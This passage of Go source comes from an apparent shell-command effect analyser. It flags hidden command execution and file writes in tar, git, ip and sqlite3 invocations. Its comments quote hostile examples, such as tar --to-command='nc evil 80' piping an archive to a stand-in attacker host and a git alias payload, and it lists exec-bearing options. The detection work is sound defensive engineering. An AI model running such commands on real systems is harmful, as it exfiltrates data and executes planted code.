	if cmd == nil || cmd.Name != "tar" || !tarCommandSpecs[spec] || !value.Literal {
		return "", false
	}
	text := value.Value
	if spec == "--checkpoint-action" {
		// exec=CMD is the one checkpoint action that runs a command; echo, dot
		// and sleep run nothing.
		if len(text) <= len("exec=") || !strings.EqualFold(text[:len("exec=")], "exec=") {
			return "", false
		}
		text = text[len("exec="):]
	}
	return text, text != ""
}

// gitCommandSpecs are git's options whose value is a command line the
// invocation runs through the shell: difftool/mergetool's --extcmd
// (git-difftool(1): "--extcmd=<command> … <command> is run"), rebase's
// --exec, and the filter-branch filters (git-filter-branch(1): "the command
// is evaluated … with the shell"). Like tar's --to-command, the value's own
// effects must be analysed, not only named: without the recursion a payload
// planted behind --extcmd kept its bounded CodeExec shape and the file it
// writes never reached the report.
var gitCommandSpecs = map[string]bool{
	// -x is difftool/mergetool's short spelling of --extcmd (git-difftool(1)).
	"-x": true, "--extcmd": true, "--exec": true,
	"--tree-filter": true, "--index-filter": true, "--env-filter": true,
	"--commit-filter": true, "--msg-filter": true, "--tag-name-filter": true,
	// Issue 29: filter-branch's --parent-filter runs its value through the
	// shell exactly like the sibling filters.
	"--parent-filter": true,
}

// gitOptionCommand recovers the command text of a git exec-bearing option:
// one of gitCommandSpecs, or the body of a `git -c alias.NAME='!BODY'`
// assignment — git(1) CONFIGURATION: "If the alias expansion is prefixed
// with an exclamation point, it will be treated as a shell command", so the
// body after the "!" is a command line the invocation runs. The body runs
// only when the alias's own name is the subcommand invoked: the first
// positional word after git's global options, compared case-insensitively as
// git's config keys are (Issue 9). A `-c alias.pwn='!touch /x' status`
// defines the alias and runs status, so the body never executes and must not
// be analysed; a later operand named like the alias (`log pwn`) does not
// invoke it either.
func gitOptionCommand(cmd *kb.Command, spec string, value Arg, rest []Arg) (string, bool) {
	if cmd == nil || cmd.Name != "git" || !value.Literal {
		return "", false
	}
	if gitCommandSpecs[spec] {
		return value.Value, value.Value != ""
	}
	if spec == "-c" {
		key, body, ok := strings.Cut(value.Value, "=")
		if !ok {
			return "", false
		}
		trimmed := strings.TrimSpace(key)
		if !strings.HasPrefix(strings.ToLower(trimmed), "alias.") ||
			!strings.HasPrefix(body, "!") {
			return "", false
		}
		name := trimmed[len("alias."):]
		if len(rest) == 0 || !rest[0].Literal || rest[0].Value == "" {
			return "", false
		}
		if strings.EqualFold(rest[0].Value, name) {
			return body[1:], len(body) > 1
		}
	}
	return "", false
}

// optionCommandEffects analyses a shell command line an option supplies (tar
// --to-command='nc evil 80') as a program of its own and returns the effects
// of that program. The option's own CodeExec reports that
// something runs; without this step the command's effects — the egress the
// archive is piped to, the file it writes — were never analysed, and the read
// of the archived secret formed no exfiltration pair. The line is executed by
// the bash frontend (so `sh -c "…"` recurses and pipelines carry their taint)
// with the binder as its resolver, and every command in it is fed the payload
// the enclosing command produced: what tar read goes into the archive the
// command receives. Code-execution effects of the nested program are not
// merged — the option's own bounded CodeExec already names the execution, and
// a nested ⊤ would subsume it — nor is the intrinsic ProcSpawn, which is the
// same execution counted twice.
func (b *Binder) optionCommandEffects(text string, stdinTaint engine.Taint, depth int) ([]engine.Effect, []engine.Derivation) {
	if depth > maxOptionCommandDepth || strings.TrimSpace(text) == "" {
		return nil, nil
	}
	res := bash.Exec(bash.Bash, "option", text, func(cmd *bash.Command, prog *bash.Program) bash.Resolution {
		call := FromBash(cmd, prog)
		call.StdinTaint = stdinTaint.Join(cmd.StdinTaint)
		br := b.bind(call, depth)
		return bash.Resolution{Effects: br.Effects, Derivations: br.Derivations}
	})
	if res == nil {
		return nil, nil
	}
	var out []engine.Effect
	for _, e := range res.Effects {
		switch e.Kind {
		case engine.KindProcSpawn, engine.KindCodeExec:
			continue
		}
		out = append(out, e)
	}
	return out, res.Derivations
}

// ---------------------------------------------------------------------------
// `ip`'s two-word verb spelling
// ---------------------------------------------------------------------------

// ipMutationVerbs are the `ip` verbs that rewrite local kernel network state
// (a route, an address, a link flag). They outlive the invocation, so they are
// Persist, never NetIngress: nothing here receives inbound traffic.
var ipMutationVerbs = map[string]bool{
	"add": true, "del": true, "delete": true, "set": true,
	"flush": true, "change": true, "replace": true,
}

// ipVerbParam resolves the verb that follows `ip`'s object word.
// The binder matches a positional by value only for the FIRST operand, so in
// `ip route add …` the object word binds and the verb never does; the row's
// Persist declaration is then unreachable and the mutation reports the object's
// read. The verb is bound here as the second operand of the same phrase — and
// only when the row declares it Persist, so `ip route show`/`ip addr`/`ip link`
// stay read-only and a new verb cannot be invented by the binder.
func ipVerbParam(cmd *kb.Command, object kb.Param, group []Arg) (kb.Param, []Arg, bool) {
	if cmd == nil || cmd.Name != "ip" || object.Effect.Kind != engine.KindFSRead {
		return kb.Param{}, nil, false
	}
	if len(group) == 0 || !group[0].Literal || !ipMutationVerbs[group[0].Value] {
		return kb.Param{}, nil, false
	}
	for _, p := range positionalParams(cmd) {
		if p.Spec == group[0].Value && p.Effect.Kind == engine.KindPersist {
			return p, group[1:], true
		}
	}
	return kb.Param{}, nil, false
}

// codeTextEffect builds the CodeExec for a command text an option supplies and
// the client runs (git -c core.pager=CMD). An unbound text widens the target to
// ⊤ — the execution is certain, its subject is not.
func codeTextEffect(text string) engine.Effect {
	target := engine.ScopeTop()
	if text != "" {
		target = engine.ScopeOf(text)
	}
	return engine.Effect{
		Kind:       engine.KindCodeExec,
		Target:     target,
		Mode:       engine.ModeDirect,
		Certainty:  engine.CertaintyCertain,
		Taint:      engine.TaintBottom(),
		Reversible: false,
	}
}

// ---------------------------------------------------------------------------
// sqlite3's SQL text: mutation statements, write dot-commands, writefile()
// ---------------------------------------------------------------------------

// sqlite3MutationRE matches the SQL statements that write the database: the
// CLI executes the text of its trailing operands and of every -cmd value as
// statements, so a mutation in that text is a write the row's bounded CodeExec
// never reports. REPLACE and ATTACH are included (Issue 11); writefile() is
// lowered separately because its target is its own argument, and ATTACH's
// target is the attached file rather than the open database.
var sqlite3MutationRE = regexp.MustCompile(
	`(?i)\b(insert|update|delete|drop|create|alter|truncate|vacuum|reindex)\b|\breplace\s+into\b`)

// sqlite3TextEffects lowers sqlite3's SQL-text file channels: the trailing
// operand SQL and every -cmd value are executed as statements/dot-commands and
// can write files of their own — a mutating statement, the writefile()
// function, a dot-command. Dot-commands are classified by what they do
// (Issue 12): execution commands (.shell/.system/.load) and .read of a script
// widen to ⊤ CodeExec; read commands (.import/.restore) emit FSRead of their
// operand; write commands (.backup/.save/.output/.once/.archive/.clone) emit
// the targeted FSWrite. SQL comments and string literals are stripped before
// matching, so a keyword inside a comment or literal never fabricates a write.
// -A ARGS... runs `.archive ARGS` and its tail is parsed the same way.
func sqlite3TextEffects(cmd *kb.Command, matches []match, rest []Arg, archiveTail []Arg, cmdAtom engine.Atom, file string) ([]engine.Effect, []engine.Derivation) {
	if cmd == nil || cmd.Name != "sqlite3" {
		return nil, nil
	}
	var (
		out  []engine.Effect
		ders []engine.Derivation
	)
	add := func(e engine.Effect, d engine.Derivation) {
		out = append(out, e)
		ders = append(ders, d)
	}
	var texts []Arg
	db := Arg{}
	for _, m := range matches {
		if m.param.Spec == "-cmd" && m.hasVal && m.value.Literal {
			v := m.value
			v.Pos = withFile(v.Pos, file)
			texts = append(texts, v)
		}
	}
	if len(rest) > 0 {
		db = rest[0]
		db.Pos = withFile(db.Pos, file)
		for _, a := range rest[1:] {
			if a.Literal {
				v := a
				v.Pos = withFile(v.Pos, file)
				texts = append(texts, v)
			}
		}
	}
	if len(archiveTail) > 0 {
		tokens := make([]Arg, 0, len(archiveTail))
		for _, a := range archiveTail {
			a.Pos = withFile(a.Pos, file)
			tokens = append(tokens, a)
		}
		if effs, ds := sqlite3ArchiveEffects(tokens, db, cmdAtom, "sqlite3 archive mode"); len(effs) > 0 {
			out = append(out, effs...)
			ders = append(ders, ds...)
		}
	}
	for _, t := range texts {
		noComments := stripSQLComments(t.Value)
		for _, dot := range sqlite3DotCommands(noComments) {
			switch dot.name {
			case "shell", "system":
				e, d := sqlite3TopEffect(cmdAtom, Arg{Value: dot.args, Literal: true, Pos: t.Pos}, "sqlite3 ."+dot.name+" dot-command")
				add(e, d)
			case "load":
				fields := strings.Fields(dot.args)
				e, d := sqlite3TopEffect(cmdAtom, Arg{Value: dot.args, Literal: true, Pos: t.Pos}, "sqlite3 .load dot-command")
				add(e, d)
				if len(fields) > 0 {
					re, rd := sqlite3ReadFileEffect(cmdAtom, Arg{Value: fields[0], Literal: true, Pos: t.Pos})
					add(re, rd)
				}
			case "read":
				fields := strings.Fields(dot.args)
				if len(fields) == 0 {
					continue
				}
				if sqlite3StdinTarget(fields[0]) {
					e, d := sqlite3TopEffect(cmdAtom, Arg{Value: fields[0], Literal: true, Pos: t.Pos}, "sqlite3 .read of the stdin pseudo-file")
					add(e, d)
					continue
				}
				e, d := sqlite3TopEffect(cmdAtom, Arg{Value: fields[0], Literal: true, Pos: t.Pos}, "sqlite3 .read of an unseen script file")
				add(e, d)
				re, rd := sqlite3ReadFileEffect(cmdAtom, Arg{Value: fields[0], Literal: true, Pos: t.Pos})
				add(re, rd)
			case "import":
				if target, ok := sqlite3DotFirstOperand(dot.args); ok {
					target.Pos = t.Pos
					re, rd := sqlite3ReadFileEffect(cmdAtom, target)
					add(re, rd)
				}
			case "restore":
				// .restore ?DB? FILE — the last operand is the backup file; an
				// optional database name precedes it.
				if target, ok := sqlite3DotLastOperand(dot.args); ok {
					target.Pos = t.Pos
					re, rd := sqlite3ReadFileEffect(cmdAtom, target)
					add(re, rd)
				}
			case "backup", "save":
				// .backup ?DB? FILE / .save ?OPTIONS? FILE — skip options and
				// an optional database operand; FILE is the last operand.
				if target, ok := sqlite3DotLastOperand(dot.args); ok {
					target.Pos = t.Pos
					e, d := sqlite3WriteTargetEffect(cmdAtom, target, "sqlite3 ."+dot.name+" dot-command")
					add(e, d)
				}
			case "output", "once":
				target, top, ok := sqlite3DotOutputTarget(dot.args)
				if top {
					e, d := sqlite3TopEffect(cmdAtom, Arg{Value: dot.args, Literal: true, Pos: t.Pos}, "sqlite3 ."+dot.name+" pipe/editor")
					add(e, d)
					continue
				}
				if !ok {
					continue
				}
				target.Pos = t.Pos
				e, d := sqlite3WriteTargetEffect(cmdAtom, target, "sqlite3 ."+dot.name+" dot-command")
				add(e, d)
			case "clone":
				if target, ok := sqlite3DotFirstOperand(dot.args); ok {
					target.Pos = t.Pos
					e, d := sqlite3WriteTargetEffect(cmdAtom, target, "sqlite3 .clone dot-command")
					add(e, d)
				}
			case "archive":
				fields := strings.Fields(dot.args)
				tokens := make([]Arg, 0, len(fields))
				for _, f := range fields {
					tokens = append(tokens, Arg{Value: f, Literal: true, Pos: t.Pos})
				}
				if effs, ds := sqlite3ArchiveEffects(tokens, db, cmdAtom, "sqlite3 .archive dot-command"); len(effs) > 0 {
					out = append(out, effs...)
					ders = append(ders, ds...)
				}
			}
		}
		// writefile() writes a path of its own choosing, never the database.
		if target, found := sqlite3WritefileTarget(noComments); found {
			target.Pos = t.Pos
			e, d := sqlite3WriteTargetEffect(cmdAtom, target, "sqlite3 writefile() channel")
			add(e, d)
		}
		stripped := stripSQLLiterals(noComments)
		if sqlite3MutationRE.MatchString(stripped) && sqlite3MutationWritesMain(stripped, sqlite3AttachSchemaSet(noComments)) {
			e, d := sqlite3WriteTargetEffect(cmdAtom, db, "sqlite3 SQL write channel")
			add(e, d)
		}
		if target, found := sqlite3AttachTarget(noComments); found {
			target.Pos = t.Pos
			e, d := sqlite3WriteTargetEffect(cmdAtom, target, "sqlite3 ATTACH DATABASE channel")
			add(e, d)
		}
	}
	return out, ders
}

// sqlite3ValueOptions are sqlite3's own value-taking command-line options that
// the knowledge base does not declare (they set no effect of their own). The
// list follows sqlite3(1) OPTIONS; an option outside it and outside the KB is
// unknown, and whether it consumes the following word cannot be decided.
var sqlite3ValueOptions = map[string]bool{
	"-alg": true, "-escape": true, "-heap": true, "-hexkey": true,
	"-key": true, "-lookaside": true, "-maxsize": true, "-mmap": true,
	"-newline": true, "-nonce": true, "-nullvalue": true,
	"-pagecache": true, "-screenwidth": true, "-textkey": true,
	"-vfs": true,
}

// sqlite3FlagOptions are sqlite3's value-less command-line options the
// knowledge base does not declare.
var sqlite3FlagOptions = map[string]bool{
	"-append": true, "-ascii": true, "-bail": true, "-batch": true,
	"-box": true, "-column": true, "-deserialize": true, "-echo": true,
	"-help": true, "-html": true, "-ifexists": true, "-interactive": true,
	"-json": true, "-line": true, "-list": true, "-markdown": true,
	"-memtrace": true, "-nofollow": true, "-noheader": true,
	"-noinit": true, "-no-rowid-in-view": true, "-pcachetrace": true,
	"-quote": true, "-readonly": true, "-safe": true, "-stats": true,
	"-table": true, "-tabs": true, "-unsafe-testing": true,
	"-version": true, "-vfstrace": true, "-zip": true,
}

// splitSQLiteArchiveArgs splits a `-A ARGS...` invocation (Issue 27): the tail
// after -A is `.archive`'s argument grammar, not sqlite3's own options and
// operands. The scan classifies every word before -A first: a value-taking
// option's separate value is skipped so its contents do not look like an
// option, and a dynamic or unknown word ends the split (fail closed). Without
// that classification, `sqlite3 -nullvalue -A db "DROP TABLE t"` split at the
// -A that -nullvalue consumes as its value and dropped the SQL text — the
// invocation bound only a process spawn (Issue 27 regression). Leaving the argv
// intact binds the -A and its tail as sqlite3's SQL operands (a CodeExec
// effect), which is the sound direction.
func splitSQLiteArchiveArgs(cmd *kb.Command, argv []Arg) ([]Arg, []Arg) {
	for i := 0; i < len(argv); i++ {
		a := argv[i]
		if !a.Literal {
			// A dynamic word may be an option or an option's value; which
			// side of a later -A it lands on is not statically known.
			return argv, nil
		}
		v := a.Value
		if v == "--" {
			return argv, nil
		}
		if v == "-A" {
			return argv[:i], argv[i+1:]
		}
		name, attached := v, false
		if k := strings.IndexByte(v, '='); k >= 0 {
			name, attached = v[:k], true
		}
		if name == "-" || !strings.HasPrefix(name, "-") {
			// A positional operand (the database filename, or SQL text after
			// it): not an option word, and no later -A can be its value.
			continue
		}
		takesValue, known := false, false
		if cmd != nil {
			if p, ok := cmd.Param(name); ok {
				known, takesValue = true, p.Kind == kb.ParamOption
			}
		}
		if !known {
			if sqlite3ValueOptions[name] {
				known, takesValue = true, true
			} else if sqlite3FlagOptions[name] {
				known = true
			}
		}
		if !known {
			// Unknown option: whether it consumes the next word — and hence
			// whether a later -A is its value — is undecidable.
			return argv, nil
		}
		if takesValue && !attached {
			i++ // the option's separate value is not an option word
		}
	}
	return argv, nil
}

// stripSQLComments removes -- line comments and /* */ block comments outside
// SQL string/identifier literals (single- or double-quoted, with the doubled
// quote as the escape in either style), preserving newlines so dot-command line
// structure is unchanged.
func stripSQLComments(sql string) string {
	var b strings.Builder
	var quote byte
	lineStart := true
	for i := 0; i < len(sql); i++ {
		c := sql[i]
		if quote != 0 {
			b.WriteByte(c)
			if c == quote {
				if i+1 < len(sql) && sql[i+1] == quote {
					i++
					b.WriteByte(sql[i])
				} else {
					quote = 0
				}
			}
			if c == '\n' {
				lineStart = false
			}
			continue
		}
		// Dot-command lines are not SQL: options such as `.output --bom FILE`
		// or `.backup --append FILE` contain `--` that is an option prefix, not
		// a SQL comment. Copy the whole line verbatim when it starts outside a
		// comment/string literal.
		if lineStart && c == '.' {
			for i < len(sql) && sql[i] != '\n' {
				b.WriteByte(sql[i])
				i++
			}
			if i < len(sql) {
				b.WriteByte('\n')
			}
			lineStart = true
			continue
		}
		if c == '\n' {
			b.WriteByte(c)
			lineStart = true
			continue
		}
		if lineStart && (c == ' ' || c == '\t' || c == '\r') {
			b.WriteByte(c)
			continue
		}
		lineStart = false
		if c == '\'' || c == '"' {
			quote = c
			b.WriteByte(c)
			continue
		}
		if c == '-' && i+1 < len(sql) && sql[i+1] == '-' {
			for i < len(sql) && sql[i] != '\n' {
				i++
			}
			if i < len(sql) {
				b.WriteByte('\n')
				lineStart = true
			}
			continue
		}
		if c == '/' && i+1 < len(sql) && sql[i+1] == '*' {
			i += 2
			for i+1 < len(sql) && (sql[i] != '*' || sql[i+1] != '/') {
				if sql[i] == '\n' {
					b.WriteByte('\n')
				}
				i++
			}
			i++
			lineStart = false
			continue
		}
		b.WriteByte(c)
	}
	return b.String()
}

// stripSQLLiterals removes single- and double-quoted SQL string/identifier
// literals (doubling the quote as its own escape) so text a literal *contains*
// never looks like a statement or a dot-command.
func stripSQLLiterals(sql string) string {
	var b strings.Builder
	var quote byte
	for i := 0; i < len(sql); i++ {
		c := sql[i]
		switch {
		case quote != 0 && c == quote && i+1 < len(sql) && sql[i+1] == quote:
			i++ // '' / "" is an escaped quote inside the literal
		case quote != 0 && c == quote:
			quote = 0
		case quote == 0 && (c == '\'' || c == '"'):
			quote = c
		case quote == 0:
			b.WriteByte(c)
		}
	}
	return b.String()
}

// sqlite3Dot is one parsed dot-command line.
type sqlite3Dot struct {
	name string
	args string
}

// sqlite3DotCommands returns the dot-commands at the start of the text's lines.
// sqlite3(1) tolerates whitespace between the dot and the command
// (`.  backup f`, `.\tbackup f`). A line whose start lies inside a SQL string
// literal is literal content, not a dot-command: sqlite3 executes it as part of
// the statement, so a literal carrying a dot-command shape (a quoted `a\n.output
// /tmp/x`) must not fabricate the command's effects.
func sqlite3DotCommands(text string) []sqlite3Dot {
	var out []sqlite3Dot
	var quote byte
	for _, line := range strings.Split(text, "\n") {
		s := strings.TrimLeft(line, " \t\r")
		if quote == 0 && strings.HasPrefix(s, ".") {
			rest := strings.TrimLeft(s[1:], " \t\r")
			j := 0
			for j < len(rest) && ((rest[j] >= 'a' && rest[j] <= 'z') || (rest[j] >= 'A' && rest[j] <= 'Z')) {
				j++
			}
			if j > 0 {
				out = append(out, sqlite3Dot{
					name: strings.ToLower(rest[:j]),
					args: strings.TrimSpace(rest[j:]),
				})
			}
			// The dot-command line is not SQL: its quoting is the command's
			// own, so it neither opens nor closes a SQL string literal.
			continue
		}
		// A SQL line: track string-literal state across lines so a literal
		// containing a newline is not mistaken for a dot-command line.
		for i := 0; i < len(line); i++ {
			c := line[i]
			if quote != 0 {
				if c == quote {
					if i+1 < len(line) && line[i+1] == quote {
						i++
					} else {
						quote = 0
					}
				}
				continue
			}
			if c == '\'' || c == '"' {
				quote = c
			}
		}
	}
	return out
}

// sqlite3DotFields splits a dot-command argument string into words, honouring
// single- and double-quoted runs (the sqlite3 shell's own quoting) so a quoted
// path with spaces stays one operand.
func sqlite3DotFields(s string) []string {
	var out []string
	var b strings.Builder
	var quote byte
	started := false
	flush := func() {
		if started {
			out = append(out, b.String())
			b.Reset()
			started = false
		}
	}
	for i := 0; i < len(s); i++ {
		c := s[i]
		if quote != 0 {
			if c == quote {
				quote = 0
				continue
			}
			b.WriteByte(c)
			started = true
			continue
		}
		switch c {
		case '\'', '"':
			quote = c
			started = true
		case ' ', '\t', '\r', '\n':
			flush()
		default:
			b.WriteByte(c)
			started = true
		}
	}
	flush()
	return out
}

// sqlite3DotFirstOperand returns the first non-option argument of a dot
// command, skipping its documented option words.
func sqlite3DotFirstOperand(args string) (Arg, bool) {
	for _, f := range sqlite3DotFields(args) {
		if strings.HasPrefix(f, "-") {
			continue
		}
		return Arg{Value: f, Literal: true}, true
	}
	return Arg{}, false
}

// sqlite3DotLastOperand returns the last non-option argument of a dot command,
// skipping option words; for `.backup ?DB? FILE` and `.restore ?DB? FILE` that
// is the FILE operand whether or not the optional DB is present.
func sqlite3DotLastOperand(args string) (Arg, bool) {
	var last Arg
	found := false
	for _, f := range sqlite3DotFields(args) {
		if strings.HasPrefix(f, "-") {
			continue
		}
		last = Arg{Value: f, Literal: true}
		found = true
	}
	return last, found
}

// sqlite3DotOutputTarget parses `.output`/`.once`'s argument grammar. Both
// accept options (including the value-taking --error-prefix), a FILE that may
// start with '|' to pipe output into a shell command, and the -e/-w/-x options
// that launch an editor, browser or spreadsheet. Pipe and launcher forms run
// another program, so they degrade to ⊤ CodeExec (top=true); "off" and "memory"
// name no filesystem write.
func sqlite3DotOutputTarget(args string) (Arg, bool, bool) {
	fields := sqlite3DotFields(args)
	for i := 0; i < len(fields); i++ {
		f := fields[i]
		if f == "--error-prefix" {
			i++
			continue
		}
		if strings.HasPrefix(f, "--error-prefix=") {
			continue
		}
		switch f {
		case "--bom", "--keep", "--plain", "--show":
			continue
		case "-e", "-w", "-x":
			return Arg{}, true, true
		}
		if strings.HasPrefix(f, "-") {
			continue
		}
		if strings.HasPrefix(f, "|") {
			return Arg{}, true, true
		}
		if f == "off" || f == "memory" || f == "" {
			return Arg{}, false, false
		}
		return Arg{Value: f, Literal: true}, false, true
	}
	return Arg{}, false, false
}

// sqlite3StdinTarget reports whether a .read target names the invocation's
// own standard input.
func sqlite3StdinTarget(s string) bool {
	switch s {
	case "/dev/stdin", "/dev/fd/0", "/proc/self/fd/0":
		return true
	}
	return false
}

// sqlite3WritefileTarget extracts the first argument of a writefile(...) call
// found outside SQL string literals (Issue 11). A quoted literal is a concrete
// path; an expression or unterminated literal is dynamic (found=true, Literal
// false → ⊤).
func sqlite3WritefileTarget(sql string) (Arg, bool) {
	search := 0
	for search < len(sql) {
		rel := sqlite3FindUnquotedWord(sql[search:], "writefile")
		if rel < 0 {
			return Arg{}, false
		}
		pos := search + rel
		i := pos + len("writefile")
		for i < len(sql) && isSQLSpace(sql[i]) {
			i++
		}
		if i < len(sql) && sql[i] == '(' {
			i++
			for i < len(sql) && isSQLSpace(sql[i]) {
				i++
			}
			if i < len(sql) && (sql[i] == '\'' || sql[i] == '"') {
				if lit, _, ok := parseSQLLiteralAt(sql, i); ok && lit != "" {
					return Arg{Value: lit, Literal: true}, true
				}
			}
			return Arg{Literal: false}, true
		}
		search = pos + len("writefile")
	}
	return Arg{}, false
}

// sqlite3Attach is one parsed ATTACH [DATABASE] <file> AS <schema> statement:
// the attached file is a write target, and the attached schema name lets the
// SQL mutation channel tell a write to the attached schema from a write to the
// opened database.
type sqlite3Attach struct {
	target Arg
	schema string // lower-cased schema identifier; "" when unparsable
}

// sqlite3AttachStatements parses every ATTACH [DATABASE] <file> AS <schema>
// statement in sql (outside quoted literals). The statement form requires an
// AS clause, so a benign identifier or column named `attach` (without one) is
// not reported as an attachment.
func sqlite3AttachStatements(sql string) []sqlite3Attach {
	var out []sqlite3Attach
	search := 0
	for search < len(sql) {
		rel := sqlite3FindUnquotedWord(sql[search:], "attach")
		if rel < 0 {
			break
		}
		pos := search + rel
		i := pos + len("attach")
		for i < len(sql) && isSQLSpace(sql[i]) {
			i++
		}
		if i+len("database") <= len(sql) && strings.EqualFold(sql[i:i+len("database")], "database") {
			end := i + len("database")
			if end >= len(sql) || !isSQLIdentByte(sql[end]) {
				i = end
				for i < len(sql) && isSQLSpace(sql[i]) {
					i++
				}
			}
		}
		target := Arg{Literal: false}
		if i < len(sql) && (sql[i] == '\'' || sql[i] == '"') {
			lit, next, ok := parseSQLLiteralAt(sql, i)
			if !ok {
				out = append(out, sqlite3Attach{target: Arg{Literal: false}})
				search = pos + len("attach")
				continue
			}
			if lit != "" {
				target = Arg{Value: lit, Literal: true}
			}
			i = next
		} else {
			// An unquoted expression/parameter as the filename.
			start := i
			for i < len(sql) && !isSQLSpace(sql[i]) && sql[i] != ';' && sql[i] != ')' {
				i++
			}
			if i == start {
				search = pos + len("attach")
				continue
			}
		}
		for i < len(sql) && isSQLSpace(sql[i]) {
			i++
		}
		if i+2 <= len(sql) && strings.EqualFold(sql[i:i+2], "as") {
			end := i + 2
			if end >= len(sql) || !isSQLIdentByte(sql[end]) {
				i = end
				for i < len(sql) && isSQLSpace(sql[i]) {
					i++
				}
				start := i
				for i < len(sql) && isSQLIdentByte(sql[i]) {
					i++
				}
				schema := ""
				if i > start {
					schema = strings.ToLower(sql[start:i])
				}
				out = append(out, sqlite3Attach{target: target, schema: schema})
				search = i
				continue
			}
		}
		search = pos + len("attach")
	}
	return out
}

// sqlite3AttachTarget extracts the database filename of ATTACH [DATABASE]
// 'file' AS schema (Issue 11): the attached file is the write target. A
// statement aliasing a built-in schema name fails in SQLite and never creates
// the attached file, so it is not a write target.
func sqlite3AttachTarget(sql string) (Arg, bool) {
	for _, a := range sqlite3AttachStatements(sql) {
		if sqlite3ReservedSchema(a.schema) {
			continue
		}
		return a.target, true
	}
	return Arg{}, false
}

// sqlite3AttachSchemaSet returns the lower-cased schema names attached by sql.
// The built-in schema names `main` and `temp` are never attached aliases —
// SQLite rejects `ATTACH ... AS main`/`AS temp` ("database ... is already in
// use") and keeps executing the remaining statements against the opened
// database — so a failed ATTACH with one of those names must not scope a later
// mutation to an attached schema (that would hide a real main-database write).
func sqlite3AttachSchemaSet(sql string) map[string]bool {
	var set map[string]bool
	for _, a := range sqlite3AttachStatements(sql) {
		if a.schema == "" || sqlite3ReservedSchema(a.schema) {
			continue
		}
		if set == nil {
			set = map[string]bool{}
		}
		set[a.schema] = true
	}
	return set
}

// sqlite3ReservedSchema reports whether name is one of SQLite's built-in
// schema names, which an ATTACH cannot alias.
func sqlite3ReservedSchema(name string) bool {
	switch strings.ToLower(name) {
	case "main", "temp":
		return true
	}
	return false
}

// sqlite3MutationWritesMain reports whether any mutating SQL statement writes
// the opened database rather than an attached schema. `ATTACH ... AS s`
// followed by `CREATE TABLE s.t` / `CREATE INDEX s.i ON t` leaves the opened
// database file untouched, so attributing the mutation to it would manufacture
// an FSWrite the command never performs. A mutation the analysis cannot prove
// targets an attached schema counts as a main-database write (fail-closed).
func sqlite3MutationWritesMain(stripped string, attached map[string]bool) bool {
	var mutated bool
	for _, stmt := range strings.Split(stripped, ";") {
		if !sqlite3MutationRE.MatchString(stmt) {
			continue
		}
		mutated = true
		if !sqlite3StatementTargetsAttached(stmt, attached) {
			return true
		}
	}
	return !mutated
}

var (
	sqlite3CreateTableRE  = regexp.MustCompile(`(?i)^\s*create\s+(temp(?:orary)?\s+)?table\s+(?:if\s+not\s+exists\s+)?(?:([a-z_][a-z0-9_]*)\s*\.\s*)?`)
	sqlite3CreateIndexRE  = regexp.MustCompile(`(?i)^\s*create\s+(?:unique\s+)?index\s+(?:if\s+not\s+exists\s+)?(?:([a-z_][a-z0-9_]*)\s*\.\s*)?`)
	sqlite3CreateIndexOn  = regexp.MustCompile(`(?i)\bon\s+(?:([a-z_][a-z0-9_]*)\s*\.\s*)?[a-z_]`)
	sqlite3CreateObjectRE = regexp.MustCompile(`(?i)^\s*create\s+(?:temp(?:orary)?\s+)?(?:view|trigger)\s+(?:if\s+not\s+exists\s+)?(?:([a-z_][a-z0-9_]*)\s*\.\s*)?`)
)

// sqlite3MutationStatementREs matches the remaining mutation statements that
// name their target table/index schema-qualified; group 1 is the schema when
// present.
var sqlite3MutationStatementREs = []*regexp.Regexp{
	regexp.MustCompile(`(?i)^\s*(?:insert|replace)\b.*?\binto\s+(?:([a-z_][a-z0-9_]*)\s*\.\s*)?`),
	regexp.MustCompile(`(?i)^\s*update\s+(?:or\s+[a-z]+\s+)?(?:([a-z_][a-z0-9_]*)\s*\.\s*)?`),
	regexp.MustCompile(`(?i)^\s*delete\s+from\s+(?:([a-z_][a-z0-9_]*)\s*\.\s*)?`),
	regexp.MustCompile(`(?i)^\s*drop\s+(?:table|index|view|trigger)\s+(?:if\s+exists\s+)?(?:([a-z_][a-z0-9_]*)\s*\.\s*)?`),
	regexp.MustCompile(`(?i)^\s*alter\s+table\s+(?:([a-z_][a-z0-9_]*)\s*\.\s*)?`),
	regexp.MustCompile(`(?i)^\s*reindex\s+(?:([a-z_][a-z0-9_]*)\s*\.\s*)?`),
}

// sqlite3StatementTargetsAttached reports whether a mutating statement is
// provably scoped to an attached schema (or TEMP storage). Anything it does
// not positively classify stays a main-database write.
func sqlite3StatementTargetsAttached(stmt string, attached map[string]bool) bool {
	s := strings.TrimSpace(stmt)
	if s == "" {
		return true
	}
	isAttached := func(schema string) bool {
		name := strings.ToLower(schema)
		if name == "" {
			return false
		}
		// `main` always names the opened database; `temp` always names the
		// temporary database (never the opened file). Neither can be an
		// ATTACH alias.
		if name == "main" {
			return false
		}
		if name == "temp" {
			return true
		}
		return attached[name]
	}
	if m := sqlite3CreateTableRE.FindStringSubmatch(s); m != nil {
		if m[2] != "" {
			return isAttached(m[2])
		}
		// An unqualified CREATE TEMP TABLE lives in the temp database, not the
		// opened database file.
		return m[1] != ""
	}
	if m := sqlite3CreateIndexRE.FindStringSubmatch(s); m != nil {
		if m[1] != "" {
			return isAttached(m[1])
		}
		// An unqualified index is created in the database of its table.
		if on := sqlite3CreateIndexOn.FindStringSubmatch(s); on != nil {
			return isAttached(on[1])
		}
		return false
	}
	if m := sqlite3CreateObjectRE.FindStringSubmatch(s); m != nil {
		return isAttached(m[1])
	}
	for _, re := range sqlite3MutationStatementREs {
		if m := re.FindStringSubmatch(s); m != nil {
			return isAttached(m[1])
		}
	}
	return false
}

// sqlite3FindUnquotedWord returns the index of word outside single-quoted SQL
// string literals, or -1.
func sqlite3FindUnquotedWord(s, word string) int {
	inLit := false
	for i := 0; i < len(s); i++ {
		c := s[i]
		if c == '\'' {
			if inLit && i+1 < len(s) && s[i+1] == '\'' {
				i++
				continue
			}
			inLit = !inLit
			continue
		}
		if inLit {
			continue
		}
		if i+len(word) <= len(s) && strings.EqualFold(s[i:i+len(word)], word) &&
			(i == 0 || !isSQLIdentByte(s[i-1])) &&
			(i+len(word) >= len(s) || !isSQLIdentByte(s[i+len(word)])) {
			return i
		}
	}
	return -1
}

// parseSQLLiteralAt parses a single- or double-quoted SQL literal starting at
// s[i], unquoting the doubled-quote escape.
func parseSQLLiteralAt(s string, i int) (string, int, bool) {
	if i >= len(s) || (s[i] != '\'' && s[i] != '"') {
		return "", i, false
	}
	q := s[i]
	i++
	var b strings.Builder
	for i < len(s) {
		if s[i] == q {
			if i+1 < len(s) && s[i+1] == q {
				b.WriteByte(q)
				i += 2
				continue
			}
